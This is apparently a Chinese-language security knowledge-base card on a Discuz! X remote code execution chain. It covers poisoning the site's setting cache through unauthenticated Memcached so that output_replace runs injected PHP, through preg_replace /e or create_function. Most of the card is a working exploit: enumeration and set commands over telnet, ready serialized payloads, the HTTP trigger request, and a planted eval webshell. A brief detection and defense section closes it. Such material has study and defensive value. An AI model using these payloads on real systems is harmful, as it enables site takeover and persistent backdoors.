---
id: web-php-rce-discuz-output-replace-setting-memcached-preg-replace-e-create-function
title: Discuz! X output_replace 的 $_G['setting']['output']['preg'] 搜索/替换数组可控导致代码执行：Memcached 未授权访问 set 覆盖 <前缀>_setting 缓存写入序列化设置，访问 forum.php?mod=ajax&inajax=yes&action=getthreadtypes 触发（老版 preg_replace /e、X3.4 preg_replace_callback+create_function）写 webshell
type: scenario
domain: web
path: web/php/rce
technique: discuz-output-replace-preg-setting-code-execution
tags:
- php
- discuz
- cms
- preg-replace
- e-modifier
- create-function
- regex-injection
- memcached
- cache-poisoning
- rce
- webshell
affected_versions: Discuz! X3.4（原文明确「最新版本 Discuz x3.4 漏洞依旧存在」；老版本同样存在，原文未给老版本具体版本号）
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1480
  verified_at: '2026-12-21T16:54:10+08:00'
  notes: 已对照原文及 11 张截图核对：getthreadtypes 分支 include footer_ajax、output_ajax 的 rewritestatus 或 havedomain 条件、output_replace 老版 preg_replace 带 e 修饰符与 X3.4 preg_replace_callback 加 create_function 两段 sink、stats cachedump 7 0 见 Vtfbsm_setting、set Vtfbsm_setting 1 0 242 与 241 的老新 payload 及 STORED、访问后 Document is empty 报错与 data/cache/ln.php 落地、preg_match 修复正则缺分隔符无效的分析、delete 恢复缓存提示，均与原文一致。affected_versions 的 Discuz! X3.4 来自原文明确表述，老版本未给具体版本号已如实注明。dedup 仅命中自身，无同链。
url: /docs/web/php/rce/web-php-rce-discuz-output-replace-setting-memcached-preg-replace-e-create-function/
draft: false
kb_aliases:
- Discuz output_replace 代码执行
- Discuz preg_replace /e create_function
- forum.php action=getthreadtypes
- $_G['setting']['output']['preg']
- Memcached 未授权 Discuz getshell
- Discuz 设置缓存投毒 RCE
- Discuz 伪静态输出替换 regex 注入
---

## 一句话结论

Discuz! 的 `output_replace()` 直接拿站点设置 `$_G['setting']['output']['preg']['search'/'replace']` 去跑正则替换：老版是 `preg_replace($search, $replace, $content)`（`/e` 修饰符使替换串被当 PHP 执行），X3.4 改成 `preg_replace_callback($value, create_function('$matches','return '.$replace.';'), $content)`（回调体也是 `$replace` 直接拼进去）。当站点的 setting 缓存在 Memcached 且 11211 未授权可达时，telnet 直连 `set <前缀>_setting 1 0 <len>` 覆盖成一份把 `output.preg.search.plugins=/.*/e`（X3.4 用 `/.*/`）、`output.preg.replace.plugins=file_put_contents('./data/cache/ln.php','<?php eval($_POST[x]);?>');`、`rewritestatus.plugins=1` 的序列化设置，再访问 `forum.php?mod=ajax&inajax=yes&action=getthreadtypes`，即写出 webshell；原文称该点直到 X3.4 都未修复，网上流传的 `preg_match` 修复正则因缺分隔符无效。

## 原理

- **调用链**：`forum.php?mod=ajax&inajax=yes&action=getthreadtypes` → `source/module/forum/forum_ajax.php` 的 `getthreadtypes` 分支 → `include template('common/footer_ajax')`；模板 `template/default/common/footer_ajax.htm` 里 `<!--{echo output_ajax()}-->` → `source/function/function_core.php` 的 `output_ajax()` 取输出缓冲；其中 `if($_G['setting']['rewritestatus'] || !empty($havedomain)) { $s = output_replace($s); }`，即只有 `rewritestatus` 非空（或配置了 domain.app）才进入替换逻辑——所以 payload 必须同时把 `rewritestatus.plugins` 置 1。
- **老版本 sink**：`output_replace()` 里 `$content = preg_replace($_G['setting']['output']['preg']['search'], $_G['setting']['output']['preg']['replace'], $content);`。search 带 `/e` 修饰符（PHP 5.x 支持）时，replacement 求值结果被当 PHP 代码执行：search `/.*/e` 匹配整段输出，replace `file_put_contents('./data/cache/ln.php','<?php eval($_POST[x]);?>');` 被执行，文件落地。
- **X3.4 sink**：PHP 5.5 废弃 `/e` 后官方把代码改为 `foreach($_G['setting']['output']['preg']['search'] as $key => $value) { $content = preg_replace_callback($value, create_function('$matches','return '.$_G['setting']['output']['preg']['replace'][$key].';'), $content); }`——`create_function` 把 `$replace` 拼成回调函数体 `return <replace>;`，`$replace` 可控即等价任意表达式执行；payload 只比老版少一个 `e`（search 用 `/.*/`）。
- **为什么能改到 setting**：Discuz 将站点设置缓存在 Memcached，键名 `<前缀>_setting`（原文经 `stats cachedump` 看到 `Vtfbsm_setting` 等）。2016 年公开的原链路是「Discuz SSRF + gopher 协议写 Memcached」；原文指出若 11211 直接绑在外网且未授权，可 telnet 直连 `set`，SSRF 这一步可以省掉。序列化 payload 是 `$_G['setting']` 的子集：`output.preg.search.plugins`、`output.preg.replace.plugins`、`rewritestatus.plugins`。
- **为什么“修复”无效**：原文引用的网上修复 `if (preg_match("(/|#|\+|%).*(/|#|\+|%)e", $_G['setting']['output']['preg']['search']) !== FALSE) { die("request error"); }` 没有正确写分隔符；PCRE 模式首字符即为分隔符（PHP 手册：分隔符可是任意非字母数字、非反斜线、非空白字符），这里 `(` 成了分隔符，模式失去原意，匹配不到 `/.*/e`（也不会按作者原意拦截），检查形同虚设。
- **收尾**：`set` 覆盖的伪设置留在缓存中，原文提醒利用完要 `delete <前缀>_setting` 恢复缓存。

## 触发条件

- Discuz! X 站点（老版本走 `preg_replace` `/e`，需 PHP 5.x；X3.4 走 `create_function`，原文 2018 年时点未修复）。
- 站点用 Memcached 缓存 settings（后台「内存工作状态」显示 MemCache 支持/已打开），且 11211 端口对攻击者直连可达（或可经 SSRF/gopher 写 11211）。
- `./data/cache/` 相对站点根可写（`file_put_contents` 落盘路径，Discuz 缓存目录通常可写），可被 Web 访问执行。

## 利用步骤

1. 确认 11211 可达且为 Discuz 的 Memcached；telnet 连接后 `stats cachedump <slab> 0` 枚举键名（原文 `stats cachedump 7 0` 看到 `Vtfbsm_setting`、`Vtfbsm_forums` 等），确定前缀。
2. 生成序列化 payload（PHP 数组）：`output.preg.search.plugins` 老版 `/.*/e`、X3.4 `/.*/`；`output.preg.replace.plugins` 为 `file_put_contents('./data/cache/ln.php','<?php eval($_POST[x]);?>');`；`rewritestatus.plugins=1`。
3. `set <前缀>_setting 1 0 <payload 字节数>`，粘贴 payload，返回 `STORED`。
4. 浏览器/curl 访问 `forum.php?mod=ajax&inajax=yes&action=getthreadtypes`（原文浏览器显示 XML 文档为空报错，说明已执行）。
5. 检查 `data/cache/ln.php` 已生成（内容 `<?php eval($_POST[x]);?>`），用 `x` 参数连接 webshell。
6. 恢复缓存：`delete <前缀>_setting`（或后台内存清理）。

## PoC

```php
<?php
// 老版本 payload（preg_replace /e）
$payload['output']['preg']['search']['plugins']  = "/.*/e";
$payload['output']['preg']['replace']['plugins'] = "file_put_contents('./data/cache/ln.php','<?php eval(\$_POST[x]);?>');";
$payload['rewritestatus']['plugins'] = 1;
echo serialize($payload);
// a:2:{s:6:"output";a:1:{s:4:"preg";a:2:{s:6:"search";a:1:{s:7:"plugins";s:5:"/.*/e";}s:7:"replace";a:1:{s:7:"plugins";s:68:"file_put_contents('./data/cache/ln.php','<?php eval($_POST[x]);?>');";}}}s:13:"rewritestatus";a:1:{s:7:"plugins";i:1;}}

// X3.4 payload（preg_replace_callback + create_function），只少一个 e
$payload['output']['preg']['search']['plugins']  = "/.*/";
// replace / rewritestatus 同上
// a:2:{s:6:"output";a:1:{s:4:"preg";a:2:{s:6:"search";a:1:{s:7:"plugins";s:4:"/.*/";}s:7:"replace";a:1:{s:7:"plugins";s:68:"file_put_contents('./data/cache/ln.php','<?php eval($_POST[x]);?>');";}}}s:13:"rewritestatus";a:1:{s:7:"plugins";i:1;}}
```

```text
telnet <target> 11211
stats cachedump 7 0
set <prefix>_setting 1 0 242
a:2:{s:6:"output";a:1:{s:4:"preg";a:2:{s:6:"search";a:1:{s:7:"plugins";s:5:"/.*/e";}s:7:"replace";a:1:{s:7:"plugins";s:68:"file_put_contents('./data/cache/ln.php','<?php eval($_POST[x]);?>');";}}}s:13:"rewritestatus";a:1:{s:7:"plugins";i:1;}}
# STORED
```

```http
GET /forum.php?mod=ajax&inajax=yes&action=getthreadtypes HTTP/1.1
Host: <target>
```

执行后 `data/cache/ln.php` 内容为 `<?php eval($_POST[x]);?>`；最后 `delete <prefix>_setting` 恢复缓存。

## 变体与关联

- 关联 [[pentest-initial-access-memcached-unauth-11211-stats-cache-read]]：Memcached 未授权访问（读/写缓存）；本卡是其写入面在 Discuz 上的具体利用。
- 关联 [[web-php-rce-discuz-globals-cookie-overwrite-preg-replace-e]]：Discuz 6.x/7.x 另一条 `preg_replace /e` 路径（Cookie 覆盖 `$GLOBALS` → `_DCACHE['smilies']` 搜索/替换数组），入口与 sink 不同、版本不同。
- 关联 [[web-php-rce-preg-replace-e-backreference-strtolower-doublequote-complex-syntax]]：`preg_replace /e` 替换串注入的另一利用形态。
- 变体：入口换成原版 Discuz SSRF + gopher 写 Memcached（无需 11211 暴露）；或换其它能覆盖 `$_G['setting']` 缓存的通道（原文结语「控制 `$G` 全局变量的方式也不仅仅只有 memcached」）。
- 变体：`replace` 表达式可换任意 PHP 代码（写任意路径 webshell、`system`、反连）；search 用任意带 `e` 的回正则。
- 边界：站点不用 Memcached 缓存设置 / 11211 不可达且无 SSRF；X3.4 若跑在 `create_function` 已移除的 PHP 8 则此 sink 失效（原文未讨论，属背景）。

## 检测与防御

- 防御：Memcached 绑定 127.0.0.1/内网并加 ACL/SASL，禁止公网访问；修复 `output_replace()`：禁止 `output.preg` 来自缓存/用户可控数据，search 与 replace 白名单化；把 `preg_replace_callback` 的回调用闭包/固定函数实现，禁止 `create_function` 拼用户串；PHP 升级到 7+/8+ 移除 `/e` 与 `create_function`。
- 检测：11211 出现非应用节点连接及 `stats cachedump`/`set`/`delete` 命令；`act=getthreadtypes` 等 ajax 端点异常访问与随后 `data/cache/*.php` 新文件；缓存值中出现 `output.preg`、`/.*/e`、`create_function`、`file_put_contents`、`eval(` 等关键词；`data/cache` 目录新增可执行文件告警。
